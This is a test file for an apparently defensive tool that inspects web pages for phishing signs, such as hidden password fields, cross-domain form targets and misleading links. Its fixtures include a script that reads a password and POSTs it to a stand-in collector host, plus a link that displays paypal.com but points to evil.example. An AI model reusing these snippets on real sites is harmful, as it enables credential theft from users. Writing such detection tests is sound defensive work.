import { beforeEach, describe, expect, it } from "vitest";
import { inspectDocument } from "../../src/analysis/dom";
import { evaluateBehaviorIndicators, inspectScripts } from "../../src/analysis/scripts";

describe("DOM inspection", () => {
  beforeEach(() => {
    document.documentElement.innerHTML = "<head></head><body></body>";
  });

  it("records a normal password form as neutral context", () => {
    document.body.innerHTML = '<form action="/session"><input type="password"><button>Sign in</button></form>';
    const result = inspectDocument(document, { currentUrl: "https://example.com/login", useComputedStyles: false });
    expect(result.loginForms).toBe(1);
    expect(result.findings).toEqual(
      expect.arrayContaining([expect.objectContaining({ id: "form.login:0", severity: "info", scoreImpact: 0 })]),
    );
  });

  it("reports a cross-domain credential destination without storing values", () => {
    document.body.innerHTML =
      '<form action="https://collector.example/submit"><input type="password" value="never-copy-me"></form>';
    const result = inspectDocument(document, { currentUrl: "https://trusted.example/login", useComputedStyles: false });
    const finding = result.findings.find((item) => item.id === "form.cross-domain-action:0");
    expect(finding?.severity).toBe("medium");
    expect(JSON.stringify(finding)).not.toContain("never-copy-me");
  });

  it("finds a concealed password field", () => {
    document.body.innerHTML = '<form><input type="password" style="opacity: 0"></form>';
    const result = inspectDocument(document, { currentUrl: "https://example.com", useComputedStyles: false });
    expect(result.findings).toEqual(
      expect.arrayContaining([expect.objectContaining({ id: "form.hidden-sensitive-field:0", severity: "high" })]),
    );
  });

  it("finds a displayed link whose real domain differs", () => {
    document.body.innerHTML = '<a href="https://evil.example/">https://paypal.com/security</a>';
    const result = inspectDocument(document, { currentUrl: "https://example.com", useComputedStyles: false });
    expect(result.findings.some((item) => item.id.startsWith("page.misleading-link:"))).toBe(true);
  });
});

describe("script and behavior inspection", () => {
  beforeEach(() => {
    document.documentElement.innerHTML = "<head></head><body></body>";
  });

  it("detects likely credential collection without retaining source code", () => {
    document.body.innerHTML = `<script>
      const password = document.querySelector('#password').value;
      fetch('https://collector.example', { method: 'POST', body: password });
    </script>`;
    const result = inspectScripts(document, { currentUrl: "https://example.com" });
    const finding = result.findings.find((item) => item.id.startsWith("script.credential-exfiltration:"));
    expect(finding?.severity).toBe("critical");
    expect(JSON.stringify(finding)).not.toContain("querySelector");
  });

  it("correlates a credential read with a nearby external request", () => {
    const findings = evaluateBehaviorIndicators(
      [
        { kind: "credential-read", timestamp: 1_000 },
        { kind: "cross-origin-request", timestamp: 2_000, targetUrl: "https://collector.example/send" },
      ],
      "https://login.example.com",
    );
    expect(findings).toEqual(
      expect.arrayContaining([expect.objectContaining({ id: "behavior.credential-exfiltration", severity: "critical" })]),
    );
  });
});

